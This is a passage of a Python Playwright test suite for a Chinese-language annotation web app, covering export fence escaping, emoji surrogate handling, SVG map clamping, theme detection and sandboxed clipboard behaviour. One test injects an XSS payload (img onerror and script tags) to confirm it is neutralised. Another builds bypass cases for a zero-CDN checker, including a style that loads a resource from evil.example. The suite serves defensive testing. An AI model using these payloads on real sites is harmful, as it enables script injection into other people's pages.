            c_4close = build_custom_v1_payload(
                case_id=f"{prefix}-fenced-4close",
                title="四反引号闭合代码块导出",
                paragraphs=[
                    {"id": "p1", "text": "```python\ns = '\\n'\n````"},
                    {"id": "p2", "text": p2_marker},
                ],
                annotations=[
                    {"id": "a1", "lens": 1, "paragraphId": "p2", "quote": "第二段正常中文讨论", "summary": "验证更长闭合围栏导出。"}
                ],
            )
            c_unclosed = build_custom_v1_payload(
                case_id=f"{prefix}-unclosed-multiline",
                title="多行标题\n```python",
                paragraphs=[
                    {"id": "p1", "text": "前文：\n```python\nx = 1"},
                    {"id": "p2", "text": p2_marker},
                ],
                annotations=[
                    {
                        "id": "a1",
                        "lens": 1,
                        "paragraphId": "p1",
                        "quote": "引言：\n```python",
                        "title": "批注标题\n```python",
                        "mechanism": "机制 `符号`\n```python",
                        "summary": "摘要前文：\n```python\nx = 1",
                        "promptQuestion": "追问首行\n```python",
                    },
                    {
                        "id": "a2",
                        "lens": 1,
                        "paragraphId": "p2",
                        "quote": "第二段正常中文讨论",
                        "title": "同卡后续批注",
                        "summary": "~~~python\ns = '\\n'\n~~~",
                    },
                ],
            )
            c_unclosed["cases"][0]["sourcePassage"]["contextNote"] = "语境说明：\n```python"
            em = c_unclosed["cases"][0]["electricMonks"]
            em["seedQuestion"] = "种子问题\n```python"
            em["monkA"]["name"] = "电子僧侣甲\n```python"
            em["monkA"]["paradigm"] = "范式甲\n```python"
            em["monkA"]["coreThesis"] = "立场甲\n```python"
            em["monkA"]["steelmanMoves"] = ["推演甲\n```python"]
            em["monkA"]["acceptedCosts"] = ["代价甲\n```python"]
            em["monkA"]["stressBoundary"] = "边界甲\n```python"
            em["collision"]["irreducibleAxes"] = [
                {"axis": "轴\n```python", "monkAPull": "甲\n```python", "monkBPull": "乙\n```python"}
            ]
            em["collision"]["sharedHiddenPremises"] = ["共享前提\n```python"]
            em["collision"]["immanentFractures"] = ["内在裂隙\n```python"]
            c_unclosed["cases"][0]["reframePrompts"] = [
                {"id": "r1", "oldFrame": "旧框架\n```python", "newQuestion": "新问题\n```python", "conceptualMove": "操作\n```python"}
            ]

            c_neg = build_custom_v1_payload(
                case_id=f"{prefix}-neg-controls",
                title="反例控制：行内三反引号与四空格缩进",
                paragraphs=[
                    {"id": "p1", "text": "```inline``` 讨论透明指标。"},
                    {"id": "p2", "text": "代码示例：\n    ```python\n    x = 1"},
                    {"id": "p3", "text": p2_marker},
                ],
                annotations=[
                    {"id": "a1", "lens": 1, "paragraphId": "p1", "quote": "透明指标", "summary": "确认不产生伪造围栏。"}
                ],
            )
            return [
                ("fenced_3bt", c_3bt, 1),
                ("fenced_3tilde", c_3tilde, 1),
                ("fenced_4close", c_4close, 1),
                ("unclosed_multiline", c_unclosed, 1),
                ("neg_controls", c_neg, 0),
            ]

        def _assert_r4_canvas_suite(target_page: Any, engine_label: str) -> None:
            for cname, payload_obj, expected_src_fences in _make_r4_cases(engine_label):
                _studio_import_json(target_page, json.dumps(payload_obj, ensure_ascii=False))
                self.assertEqual(
                    target_page.locator('[data-testid="studio-error"]').first.inner_text().strip(),
                    "",
                    f"[{engine_label}:{cname}] unexpected studio-error",
                )
                cv_raw = open_export(target_page, "canvas")
                close_export(target_page)
                ok_r4, errs_r4, parsed_r4 = validate_json_canvas_1_0(
                    cv_raw, require_cjk_width=True, min_margin_px=40
                )
                self.assertTrue(
                    ok_r4,
                    f"[{engine_label}:{cname}] live .canvas failed validate_json_canvas_1_0: {errs_r4}\n{cv_raw[:1400]}",
                )
                text_nodes = [n for n in parsed_r4["nodes"] if n.get("type") == "text"]
                self.assertGreaterEqual(len(text_nodes), 2)
                for tn in text_nodes:
                    unclosed_tn, _, _ = _scan_cm_fences(tn["text"])
                    self.assertFalse(
                        unclosed_tn,
                        f"[{engine_label}:{cname}] node {tn['id']} left unclosed CM §4.5 fence:\n{tn['text']}",
                    )

                src_nodes = [n for n in text_nodes if n["text"].startswith("## 原文材料")]
                self.assertEqual(len(src_nodes), 1)
                src_txt = src_nodes[0]["text"]
                _, src_opens, src_outside = _scan_cm_fences(src_txt)
                self.assertEqual(
                    src_opens,
                    expected_src_fences,
                    f"[{engine_label}:{cname}] expected {expected_src_fences} CM §4.5 fence(s) in Source card, got {src_opens}:\n{src_txt}",
                )
                self.assertTrue(
                    any(p2_marker in ln for ln in src_outside),
                    f"[{engine_label}:{cname}] downstream paragraph swallowed by code fence:\n{src_txt}",
                )
                if cname == "unclosed_multiline":
                    self.assertTrue(
                        any(ln == "> 语境说明：" for ln in src_outside)
                        and any(ln == "> ```python" for ln in src_outside),
                        f"[{engine_label}:{cname}] multi-line contextNote not properly blockquoted:\n{src_txt}",
                    )
                    l1_nodes = [n for n in text_nodes if n["text"].startswith("### L1 ·")]
                    self.assertEqual(len(l1_nodes), 1)
                    l1_txt = l1_nodes[0]["text"]
                    _, _, l1_outside = _scan_cm_fences(l1_txt)
                    self.assertTrue(
                        any(ln == "> 「引言：" for ln in l1_outside)
                        and any(ln == "> ```python」" for ln in l1_outside),
                        f"[{engine_label}:{cname}] multi-line ann.quote not properly blockquoted:\n{l1_txt}",
                    )
                    self.assertTrue(
                        any("追问首行" in ln for ln in l1_outside)
                        and any("同卡后续批注" in ln for ln in l1_outside),
                        f"[{engine_label}:{cname}] downstream Lens content swallowed by fence:\n{l1_txt}",
                    )
                elif cname == "neg_controls":
                    self.assertTrue(
                        any("**[p1]** ```inline``` 讨论透明指标。" == ln for ln in src_outside),
                        f"[{engine_label}:{cname}] inline 3-backtick paragraph altered:\n{src_txt}",
                    )
                    self.assertTrue(
                        any(ln == "**[p2]** 代码示例：" for ln in src_outside)
                        and any(ln == "    ```python" for ln in src_outside),
                        f"[{engine_label}:{cname}] 4-space indented code block altered:\n{src_txt}",
                    )

        _assert_r4_canvas_suite(page, "chromium")
        trap.assert_clean()

        with isolated_page(engine="firefox") as (ff_page, ff_trap):
            ff_page.goto(file_url(self.paths.template_html), wait_until="load")
            wait_for_app_ready(ff_page)
            _assert_r4_canvas_suite(ff_page, "firefox")
            ff_trap.assert_clean()

    def test_t5_ui_05_five_way_overlap_repeated_quotes_surrogate_guard_and_kbd_delta(self) -> None:
        """T5-UI-05 & T5-UI-10: 5-way/4-way overlap, repeated-quote offsets, surrogate guard, kbd delta & roving tabindex."""
        page, trap = self._open_live_html(self.paths.template_html)

        p1_text = "🔥治理分析：公平与公平之间的制度中介结构完全展开。"
        # JS String.prototype.slice uses UTF-16 code units (🔥 is 2 UTF-16 code units)
        def _utf16_offset(s: str, cp_idx: int) -> int:
            return len(s[:cp_idx].encode("utf-16-le")) // 2

        first_cp = p1_text.index("公平")
        second_cp = p1_text.index("公平", first_cp + 1)
        first_fair = _utf16_offset(p1_text, first_cp)
        second_fair = _utf16_offset(p1_text, second_cp)

        payload = build_custom_v1_payload(
            case_id="overlap-5way-surrogate",
            paragraphs=[{"id": "p1", "text": p1_text}],
            annotations=[
                # 5-way overlap on "制度中介结构"
                {"id": "o1", "lens": 1, "paragraphId": "p1", "quote": "制度中介结构完全展开", "title": "OV_L1", "summary": "S1"},
                {"id": "o2", "lens": 2, "paragraphId": "p1", "quote": "制度中介结构完全", "title": "OV_L2", "summary": "S2"},
                {"id": "o3", "lens": 3, "paragraphId": "p1", "quote": "制度中介结构", "title": "OV_L3", "summary": "S3"},
                {"id": "o4", "lens": 4, "paragraphId": "p1", "quote": "中介结构", "title": "OV_L4", "summary": "S4"},
                {"id": "o5", "lens": 5, "paragraphId": "p1", "quote": "中介结构", "title": "OV_L5", "summary": "S5"},
                # Same-lens extra overlap
                {"id": "o3b", "lens": 3, "paragraphId": "p1", "quote": "制度中介", "title": "OV_L3B", "summary": "S3B"},
                # Repeated substring disambiguated by startOffset/endOffset
                {"id": "rep1", "lens": 1, "paragraphId": "p1", "quote": "公平", "startOffset": first_fair, "endOffset": first_fair + 2, "title": "REP_FIRST", "summary": "First 公平"},
                {"id": "rep2", "lens": 2, "paragraphId": "p1", "quote": "公平", "startOffset": second_fair, "endOffset": second_fair + 2, "title": "REP_SECOND", "summary": "Second 公平"},
                # Lone high-surrogate quote attacking 🔥 emoji
                {"id": "surr1", "lens": 4, "paragraphId": "p1", "quote": "\ud83d", "title": "LONE_SURROGATE", "summary": "Must NOT split emoji"},
            ],
        )
        # Note: use json.dumps(..., ensure_ascii=True) so \ud83d stays valid JSON escape for JS JSON.parse!
        _studio_import_json(page, json.dumps(payload, ensure_ascii=True))
        self.assertEqual(page.locator('[data-testid="studio-error"]').first.inner_text().strip(), "")

        switch_tab(page, "tab-lens")
        # 1) Verbatim paragraph text preserved & ZERO nested <mark><mark>
        self.assertEqual(extract_visible_paragraph_texts(page), [p1_text])
        self.assertEqual(page.locator('[data-testid="source-passage"] mark mark').count(), 0)

        # 2) Lone high-surrogate did NOT split 🔥 across <mark> and text node
        mark_cps = page.locator('[data-testid="source-passage"] mark.dl-span').evaluate_all(
            """(els) => els.map((e) => {
                const clone = e.cloneNode(true);
                clone.querySelectorAll('[aria-hidden="true"]').forEach((n) => n.remove());
                const t = clone.textContent || '';
                const hasLone = Array.from({length: t.length}, (_, i) => t.charCodeAt(i)).some((c, i, arr) => {
                    if (c >= 0xd800 && c <= 0xdbff) return !(i + 1 < arr.length && arr[i+1] >= 0xdc00 && arr[i+1] <= 0xdfff);
                    if (c >= 0xdc00 && c <= 0xdfff) return !(i > 0 && arr[i-1] >= 0xd800 && arr[i-1] <= 0xdbff);
                    return false;
                });
                return { text: t, hasLone };
            })"""
        )
        self.assertFalse(any(m["hasLone"] for m in mark_cps), f"Surrogate pair split detected: {mark_cps}")
        self.assertIn("LONE_SURROGATE", page.locator(".dl-app").first.inner_text())

        # 3) 5-way overlap span exists, stacks all 5 lenses in Inspector, and Prev/Next steps cleanly
        five_way = page.locator('[data-testid="source-passage"] mark.dl-span[data-lenses="1,2,3,4,5"]').first
        five_way.wait_for(state="visible")
        five_way.click()
        insp5 = page.locator('[data-testid="inspector-panel"]').first.inner_text()
        for title in ("OV_L1", "OV_L2", "OV_L3", "OV_L4", "OV_L5"):
            self.assertIn(title, insp5)
        page.locator('[data-testid="inspector-next"]').first.click()
        insp_after_next = page.locator('[data-testid="inspector-panel"]').first.inner_text()
        self.assertNotEqual(insp5, insp_after_next)

        # 4) Repeated "公平" anchored distinctly as lens 1 and lens 2
        rep_l1 = page.locator('[data-testid="source-passage"] mark.dl-span[data-lenses="1"]').first
        rep_l2 = page.locator('[data-testid="source-passage"] mark.dl-span[data-lenses="2"]').first
        rep_l1.focus()
        rep_l1.press("Enter")
        insp_a = page.locator('[data-testid="inspector-panel"]').first.inner_text().strip()
        self.assertIn("REP_FIRST", insp_a)
        rep_l2.focus()
        rep_l2.press("Space")
        insp_b = page.locator('[data-testid="inspector-panel"]').first.inner_text().strip()
        self.assertIn("REP_SECOND", insp_b)
        self.assertNotEqual(insp_a, insp_b)

        # 5) Tablist roving tabindex (ArrowRight / End / Home / ArrowLeft)
        tab_lens = page.locator('[data-testid="tab-lens"]').first
        tab_lens.focus()
        tab_lens.press("ArrowRight")
        self.assertEqual(page.locator('[data-testid="tab-map"]').first.get_attribute("aria-selected"), "true")
        page.locator('[data-testid="tab-map"]').first.press("End")
        self.assertEqual(page.locator('[data-testid="tab-studio"]').first.get_attribute("aria-selected"), "true")
        page.locator('[data-testid="tab-studio"]').first.press("Home")
        self.assertEqual(page.locator('[data-testid="tab-lens"]').first.get_attribute("aria-selected"), "true")
        page.locator('[data-testid="tab-lens"]').first.press("ArrowLeft")
        self.assertEqual(page.locator('[data-testid="tab-studio"]').first.get_attribute("aria-selected"), "true")
        trap.assert_clean()

    def test_t5_ui_06_svg_tension_map_self_loop_coincident_and_extreme_coords_mobile(self) -> None:
        """T5-UI-06: Self-loop filtering, coincident/missing/extreme coords clamped <= 12000px, mobile 360px clean."""
        page, trap = self._open_live_html(self.paths.template_html)

        payload = build_custom_v1_payload(
            case_id="extreme-map",
            tension_map={
                "nodes": [
                    {"id": "n1", "label": "重合节点甲", "category": "signifier", "lens": 1, "detail": "D1", "x": 200, "y": 200},
                    {"id": "n2", "label": "重合节点乙", "category": "mediator", "lens": 2, "detail": "D2", "x": 200, "y": 200},
                    {"id": "n3", "label": "缺失坐标节点", "category": "tension", "lens": 3, "detail": "D3", "x": "bad", "y": None},
                    {"id": "n4", "label": "极端坐标节点", "category": "observer", "lens": 4, "detail": "D4", "x": 500000, "y": -500000},
                ],
                "edges": [
                    {"id": "e1", "from": "n1", "to": "n2", "relation": "重合边", "polarity": "mediates"},
                    {"id": "e2", "from": "n2", "to": "n4", "relation": "远距边", "polarity": "tension"},
                    {"id": "e_self", "from": "n1", "to": "n1", "relation": "自环应过滤", "polarity": "undermines"},
                ],
            },
        )
        _studio_import_json(page, json.dumps(payload, ensure_ascii=False))
        self.assertEqual(page.locator('[data-testid="studio-error"]').first.inner_text().strip(), "")

        switch_tab(page, "tab-map")
        svg = page.locator('[data-testid="tension-map-svg"]').first
        svg.wait_for(state="visible")

        # Zero NaN paths, zero self-loop rendered, SVG dimensions clamped <= 12000px
        info = svg.evaluate(
            """(el) => {
                const vb = (el.getAttribute('viewBox') || '').split(/\\s+/).map(Number);
                const paths = Array.from(el.querySelectorAll('path')).map((p) => p.getAttribute('d') || '');
                const edges = Array.from(el.querySelectorAll('.dl-map-edge')).map((g) => ({
                    from: g.getAttribute('data-from'), to: g.getAttribute('data-to')
                }));
                return {
                    vbW: vb[2] || 0,
                    vbH: vb[3] || 0,
                    styleW: parseFloat(el.style.width || '0'),
                    styleH: parseFloat(el.style.height || '0'),
                    hasNaN: paths.some((d) => /NaN|Infinity/i.test(d)),
                    edges,
                };
            }"""
        )
        self.assertFalse(info["hasNaN"], f"NaN/Infinity in SVG path: {info}")
        self.assertFalse(any(e["from"] == e["to"] for e in info["edges"]), f"Self-loop rendered: {info['edges']}")
        self.assertLessEqual(info["vbW"], 12000)
        self.assertLessEqual(info["vbH"], 12000)
        self.assertLessEqual(info["styleW"], 12000)
        self.assertLessEqual(info["styleH"], 12000)

        # Mouse click on top-stacked node + keyboard activation on occluded coincident & extreme nodes
        nodes = page.locator('[data-testid="tension-map-svg"] [role="button"]')
        self.assertEqual(nodes.count(), 4)
        nodes.nth(1).click()
        d1 = page.locator('[data-testid="map-node-detail"]').first.inner_text().strip()
        self.assertIn("重合节点乙", d1)
        nodes.nth(0).focus()
        nodes.nth(0).press("Enter")
        d0 = page.locator('[data-testid="map-node-detail"]').first.inner_text().strip()
        self.assertIn("重合节点甲", d0)
        self.assertNotEqual(d1, d0)
        nodes.nth(3).focus()
        nodes.nth(3).press("Enter")
        d3 = page.locator('[data-testid="map-node-detail"]').first.inner_text().strip()
        self.assertIn("极端坐标节点", d3)
        self.assertNotEqual(d0, d3)
        nodes.nth(2).focus()
        nodes.nth(2).press("Space")
        d2 = page.locator('[data-testid="map-node-detail"]').first.inner_text().strip()
        self.assertIn("缺失坐标节点", d2)
        self.assertNotEqual(d3, d2)

        # Check >=12px labels across zoom out (90%), reset (100%), zoom in (175%) & 360x640 mobile
        page.locator('[data-testid="map-zoom-out"]').first.click()
        for zoom_label in ("zoom-out", "reset", "zoom-in"):
            if zoom_label == "reset":
                page.locator('[data-testid="map-zoom-reset"]').first.click()
            elif zoom_label == "zoom-in":
                for _ in range(3):
                    page.locator('[data-testid="map-zoom-in"]').first.click()
            sizes = page.locator('[data-testid="tension-map-svg"] text').evaluate_all(
                "(els) => els.map((t) => parseFloat(getComputedStyle(t).fontSize || '0'))"
            )
            self.assertGreaterEqual(min(sizes), 12.0, f"SVG text < 12px at {zoom_label}: {sizes}")

        page.set_viewport_size({"width": 360, "height": 640})
        _flush_raf(page)
        no_overflow = page.evaluate("() => document.documentElement.scrollWidth <= document.documentElement.clientWidth")
        self.assertTrue(no_overflow, "Mobile 360px page horizontal overflow on extreme tensionMap")
        trap.assert_clean()

    def test_t5_ui_07_css_color4_host_theme_detection_chromium_and_firefox(self) -> None:
        """T5-UI-04 & T5-UI-R2-04: Modern CSS Color 4 / Tailwind v4 host `--background` formats + fallbacks in Chromium & Firefox."""
        if not self.paths.template_html.exists():
            raise AssertionError(f"Template HTML missing: {self.paths.template_html}")

        light_mq_cases: list[tuple[str, str, str]] = [
            ("#161513", "", "dark"),
            ("#121418ff", "", "dark"),
            ("#111f", "", "dark"),
            ("rgb(18, 20, 24)", "", "dark"),
            ("rgb(18.5, 20.2, 24.0)", "", "dark"),
            ("rgb(18 20 24)", "", "dark"),
            ("rgb(18 20 24 / 1)", "", "dark"),
            ("rgb(18 20 24 / 80%)", "", "dark"),
            ("rgba(18 20 24 / 90%)", "", "dark"),
            ("rgb(10% 10% 10%)", "", "dark"),
            ("color(srgb 0.07 0.08 0.09)", "", "dark"),
            ("color(srgb 0.07 0.08 0.09 / 0.9)", "", "dark"),
            ("color(display-p3 0.05 0.05 0.06)", "", "dark"),
            ("hsl(220 15% 10%)", "", "dark"),
            ("hsl(0.5turn 20% 10%)", "", "dark"),
            ("hsl(220deg 15% 10% / 90%)", "", "dark"),
            ("oklch(0.145 0 0)", "", "dark"),
            ("oklch(0.98 0 0)", "", "light"),
            ("color(srgb 7e-2 8e-2 9e-2)", "", "dark"),
            ("rgb(1.8e1 2e1 2.4e1)", "", "dark"),
            ("hwb(220 5% 85%)", "", "dark"),
            ("hsl(none 0% 10%)", "", "dark"),
            ("black", "", "dark"),
            ("rgb(246 242 234)", "", "light"),
            # T5-UI-R3-03: CSS Color 5 light-dark() across default, explicit dark, and explicit light color-scheme
            ("light-dark(#f8f6f1, #161513)", "", "light"),
            ("light-dark(#f8f6f1, #161513)", "dark", "dark"),
            ("light-dark(#f8f6f1, #161513)", "light", "light"),
            # Transparent, context-dependent keywords & invalid CSS comma colors must fall back to prefers-color-scheme: light
            ("oklch(0.145 0 0 / 0)", "", "light"),
            ("#0000", "", "light"),
            ("currentcolor", "", "light"),
            ("transparent", "", "light"),
            ("rgb(10%, 20, 30)", "", "light"),
            ("hsl(220, 15, 10)", "", "light"),
        ]
        dark_mq_fallback_cases: list[tuple[str, str, str]] = [
            ("oklch(0.98 0 0)", "", "light"),
            ("#0000", "", "dark"),
            ("oklch(0.98 0 0)", "", "light"),
            ("currentcolor", "", "dark"),
            ("oklch(0.98 0 0)", "", "light"),
            ("transparent", "", "dark"),
            ("oklch(0.98 0 0)", "", "light"),
            ("oklch(0.145 0 0 / 0)", "", "dark"),
            ("oklch(0.98 0 0)", "", "light"),
            ("rgb(10%, 20, 30)", "", "dark"),
            ("oklch(0.98 0 0)", "", "light"),
            ("hsl(220, 15, 10)", "", "dark"),
            # T5-UI-R3-03: CSS Color 5 light-dark() under dark MQ in BOTH Chromium and Firefox
            ("oklch(0.98 0 0)", "", "light"),
            ("light-dark(#f8f6f1, #161513)", "", "dark"),
            ("light-dark(#f8f6f1, #161513)", "light", "light"),
            ("light-dark(#f8f6f1, #161513)", "dark", "dark"),
            ("color(display-p3 0.05 0.05 0.06)", "", "dark"),
        ]
        tpl_url = file_url(self.paths.template_html)

        for engine in ("chromium", "firefox"):
            with isolated_page(engine=engine, color_scheme="light") as (page, trap):
                page.goto(tpl_url, wait_until="load")
                wait_for_app_ready(page)
                for bg_val, cs_val, expected_theme in light_mq_cases:
                    page.evaluate(
                        """([bg, cs]) => {
                            document.documentElement.removeAttribute('data-theme');
                            document.documentElement.classList.remove('light', 'dark');
                            document.documentElement.style.colorScheme = cs || '';
                            document.documentElement.style.setProperty('--background', bg);
                            window.dispatchEvent(new CustomEvent('themechange'));
                        }""",
                        [bg_val, cs_val],
                    )
                    wait_for_theme(page, expected_theme)
                    actual = page.locator(".dl-app").first.get_attribute("data-theme")
                    self.assertEqual(
                        actual,
                        expected_theme,
                        f"[{engine}/light-mq cs={cs_val!r}] --background={bg_val!r} resolved to {actual!r}, expected {expected_theme!r}",
                    )
                trap.assert_clean()

            with isolated_page(engine=engine, color_scheme="dark") as (page, trap):
                page.goto(tpl_url, wait_until="load")
                wait_for_app_ready(page)
                for bg_val, cs_val, expected_theme in dark_mq_fallback_cases:
                    page.evaluate(
                        """([bg, cs]) => {
                            document.documentElement.removeAttribute('data-theme');
                            document.documentElement.classList.remove('light', 'dark');
                            document.documentElement.style.colorScheme = cs || '';
                            document.documentElement.style.setProperty('--background', bg);
                            window.dispatchEvent(new CustomEvent('themechange'));
                        }""",
                        [bg_val, cs_val],
                    )
                    wait_for_theme(page, expected_theme)
                    actual = page.locator(".dl-app").first.get_attribute("data-theme")
                    self.assertEqual(
                        actual,
                        expected_theme,
                        f"[{engine}/dark-mq cs={cs_val!r}] --background={bg_val!r} resolved to {actual!r}, expected {expected_theme!r}",
                    )
                trap.assert_clean()

    def test_t5_ui_08_sandboxed_srcdoc_studio_roundtrip_and_clipboard_denied_both_browsers(self) -> None:
        """T5-UI-10: Sandboxed srcdoc Studio quick-create/draft-remove/roundtrip + Permissions-Policy clipboard fallback."""
        _, tpl_html = read_utf8_no_bom(self.paths.template_html)
        demo_bytes, _ = read_utf8_no_bom(self.paths.demo_html)

        # (1) Sandboxed srcdoc + strict CSP Studio full workflow in BOTH Chromium and Firefox
        for engine in ("chromium", "firefox"):
            with isolated_page(engine=engine, viewport=(1320, 880)) as (page, trap):
                fl, _ = load_in_sandboxed_iframe(
                    page, tpl_html, inject_strict_csp=True, trap_unhandled_rejection=True
                )
                switch_tab(fl, "tab-studio")
                fl.locator('[data-testid="studio-title-input"]').first.fill(f"沙箱工坊-{engine}")
                fl.locator('[data-testid="studio-text-input"]').first.fill(
                    "沙箱环境中的技术中介分析与概念重构验证段落。"
                )
                # Add 2 drafts, remove 1 draft, verify draft count drops 2 -> 1
                fl.locator('[data-testid="studio-quote-input"]').first.fill("技术中介")
                fl.locator('[data-testid="studio-lens-select"]').first.select_option("2")
                fl.locator('[data-testid="studio-summary-input"]').first.fill("保留的草稿批注")
                fl.locator('[data-testid="studio-add-draft-btn"]').first.click()

                fl.locator('[data-testid="studio-quote-input"]').first.fill("概念重构")
                fl.locator('[data-testid="studio-lens-select"]').first.select_option("5")
                fl.locator('[data-testid="studio-summary-input"]').first.fill("将被删除的草稿批注")
                fl.locator('[data-testid="studio-add-draft-btn"]').first.click()

                draft_btns = fl.locator("#dl-draft-list button")
                self.assertEqual(draft_btns.count(), 2)
                draft_btns.nth(1).click()
                self.assertEqual(fl.locator("#dl-draft-list button").count(), 1)

                # Create case -> verify Inspector -> Copy JSON -> modify -> Re-import
                fl.locator('[data-testid="studio-create-btn"]').first.click()
                switch_tab(fl, "tab-lens")
                span = fl.locator('[data-testid="source-passage"] mark.dl-span[data-lenses="2"]').first
                span.wait_for(state="visible")
                span.click()
                self.assertIn("保留的草稿批注", fl.locator('[data-testid="inspector-panel"]').first.inner_text())

                switch_tab(fl, "tab-studio")
                fl.locator('[data-testid="studio-copy-json-btn"]').first.click()
                copied_json = fl.locator('[data-testid="studio-json-input"]').first.input_value()
                parsed = json.loads(copied_json)
                parsed["cases"][0]["id"] = f"sb-rt-{engine}"
                parsed["cases"][0]["title"] = f"沙箱往返-{engine}"
                parsed["activeCaseId"] = f"sb-rt-{engine}"
                fl.locator('[data-testid="studio-json-input"]').first.fill(json.dumps(parsed, ensure_ascii=False))
                fl.locator('[data-testid="studio-import-btn"]').first.click()
                self.assertIn(f"沙箱往返-{engine}", fl.locator(".dl-app").first.inner_text())

                # Export Wiki & Canvas modals in sandboxed iframe (zero downloads, valid outputs)
                md = open_export(fl, "wiki")
                ok_m, errs_m, _ = validate_obsidian_markdown(md, check_frontmatter=True, require_dialectica_tag=True)
                self.assertTrue(ok_m, f"[{engine}] sandbox Wiki invalid: {errs_m}")
                fl.locator('[data-testid="export-copy-btn"]').first.click()
                close_export(fl)

                cv = open_export(fl, "canvas")
                ok_c, errs_c, _ = validate_json_canvas_1_0(cv, require_cjk_width=True, min_margin_px=40)
                self.assertTrue(ok_c, f"[{engine}] sandbox Canvas invalid: {errs_c}")
                fl.locator('[data-testid="export-copy-btn"]').first.click()
                close_export(fl)

                _flush_raf(page)
                self.assertEqual(trap.downloads, [])
                trap.assert_clean()

        # (2) Local HTTP server with Permissions-Policy: clipboard-write=() + document.execCommand = () => false
        class _PolicyHandler(BaseHTTPRequestHandler):
            def do_GET(self) -> None:  # noqa: N802
                self.send_response(200)
                self.send_header("Content-Type", "text/html; charset=utf-8")
                self.send_header("Permissions-Policy", "clipboard-write=()")
                self.send_header("Content-Length", str(len(demo_bytes)))
                self.end_headers()
                self.wfile.write(demo_bytes)

            def log_message(self, format: str, *args: Any) -> None:  # noqa: A002
                return

        server = ThreadingHTTPServer(("127.0.0.1", 0), _PolicyHandler)
        port = server.server_address[1]
        th = threading.Thread(target=server.serve_forever, daemon=True)
        th.start()
        try:
            with isolated_page(
                engine="chromium",
                init_script="document.execCommand = () => false;",
            ) as (page, trap):
                # Allow localhost 127.0.0.1 while still blocking any non-loopback external HTTP(S)
                page.unroute("**/*")

                def _local_only_route(route: Any) -> None:
                    url = route.request.url
                    if url.startswith(f"http://127.0.0.1:{port}/"):
                        route.continue_()
                    elif url.startswith(("http://", "https://")):
                        trap.external_requests.append(url)
                        route.abort("blockedbyclient")
                    else:
                        route.continue_()

                page.route("**/*", _local_only_route)
                page.goto(f"http://127.0.0.1:{port}/demo.html", wait_until="load")
                wait_for_app_ready(page)

                switch_tab(page, "tab-studio")
                page.locator('[data-testid="studio-copy-json-btn"]').first.click()
                _flush_raf(page)
                self.assertIn("手动复制", page.locator("#dl-studio-notice").first.inner_text())

                open_export(page, "wiki")
                page.locator('[data-testid="export-copy-btn"]').first.click()
                _flush_raf(page)
                self.assertIn("Ctrl/Cmd+C", page.locator("#dl-export-status").first.inner_text())
                close_export(page)
                trap.assert_clean()
        finally:
            server.shutdown()
            server.server_close()

    def test_t5_ui_09_explicit_s06_case2_xss_and_post_xss_exports_plus_filereader(self) -> None:
        """T5-UI-10: Explicit s06-case-2 selection, post-XSS Wiki/Canvas validation, and FileReader duplicate-ID upload."""
        page, trap = self._open_live_html(self.paths.demo_html)

        xss = '<img src=x onerror="window.__xss=1"><script>window.__xss=1</script>'
        c1 = build_custom_v1_payload(case_id="s06-case-1", title=f"Case1 {xss}")["cases"][0]
        c2 = build_custom_v1_payload(
            case_id="s06-case-2",
            title=f"Case2 {xss}",
            paragraphs=[{"id": "p1", "text": f"安全验证段落 {xss} 与透明指标分析。"}],
            annotations=[
                {"id": "a2", "lens": 2, "paragraphId": "p1", "quote": "透明指标", "title": f"T {xss}", "summary": f"S {xss}"}
            ],
        )["cases"][0]
        bundle = {"schemaVersion": "dialectica-lens/v1", "activeCaseId": "s06-case-1", "cases": [c1, c2]}
        _studio_import_json(page, json.dumps(bundle, ensure_ascii=False))

        # Explicitly select s06-case-2 and verify exact <select> value
        select_case(page, "s06-case-2")
        cur_val = page.locator('[data-testid="case-selector"]').first.evaluate("(el) => el.value")
        self.assertEqual(cur_val, "s06-case-2")

        for tab in ("tab-lens", "tab-map", "tab-monks", "tab-studio"):
            switch_tab(page, tab)

        md = open_export(page, "wiki")
        ok_m, errs_m, _ = validate_obsidian_markdown(md, check_frontmatter=True, require_dialectica_tag=True)
        self.assertTrue(ok_m, f"Post-XSS s06-case-2 Wiki invalid: {errs_m}")
        close_export(page)

        cv = open_export(page, "canvas")
        ok_c, errs_c, _ = validate_json_canvas_1_0(cv, require_cjk_width=True, min_margin_px=40)
        self.assertTrue(ok_c, f"Post-XSS s06-case-2 Canvas invalid: {errs_c}")
        close_export(page)

        self.assertIsNone(page.evaluate("() => window.__xss"))
        self.assertEqual(page.locator("img[src='x']").count(), 0)

        # FileReader .json upload with colliding case ID 'ai-alignment-tool' resolves to 'ai-alignment-tool-2'
        tmp = _mkdtemp_700("teamwork_t5_ui09_")
        try:
            upload_file = tmp / "dup_id.json"
            dup_payload = build_custom_v1_payload(case_id="ai-alignment-tool", title="重复ID文件上传测试")
            upload_file.write_text(json.dumps(dup_payload, ensure_ascii=False), encoding="utf-8")

            switch_tab(page, "tab-studio")
            page.locator('[data-testid="studio-file-input"]').first.set_input_files(str(upload_file))
            page.wait_for_function(
                "() => (document.getElementById('dl-studio-json').value || '').includes('重复ID文件上传测试')",
                timeout=5000,
            )
            page.locator('[data-testid="studio-import-btn"]').first.click()
            new_val = page.locator('[data-testid="case-selector"]').first.evaluate("(el) => el.value")
            self.assertEqual(new_val, "ai-alignment-tool-2")
        finally:
            shutil.rmtree(tmp, ignore_errors=True)
        trap.assert_clean()

    def test_t5_ui_10_static_and_helper_validator_self_hardening_probes(self) -> None:
        """T5-UI-02, T5-UI-04, T5-UI-07, T5-UI-08, T5-UI-09: Direct anti-vacuity probes on hardened E2E helpers."""
        # 1) Live Template & Demo MUST pass hardened check_zero_cdn_static
        tpl_art = parse_html_artifact(self.paths.template_html)
        demo_art = parse_html_artifact(self.paths.demo_html)
        ok_t, errs_t = check_zero_cdn_static(tpl_art)
        ok_d, errs_d = check_zero_cdn_static(demo_art)
        self.assertTrue(ok_t, f"Live Template failed hardened Zero-CDN check: {errs_t}")
        self.assertTrue(ok_d, f"Live Demo failed hardened Zero-CDN check: {errs_d}")

        # 2) All 53/53 Zero-CDN, dangerous-URI, nested srcdoc, CSS-escape & Worker bypasses MUST be caught (T5-UI-R2-03 + T5-UI-R3-02)
        def _nest_srcdoc(inner_html: str, depth: int) -> str:
            cur = inner_html
            for _ in range(depth):
                cur = f'<iframe srcdoc="{html.escape(cur, quote=True)}"></iframe>'
            return cur

        base_html = tpl_art.text
        bypasses = [
            ("inline_style_bg_url", base_html.replace("</body>", '<div style="background:url(https://evil.example/bg.png)"></div></body>')),
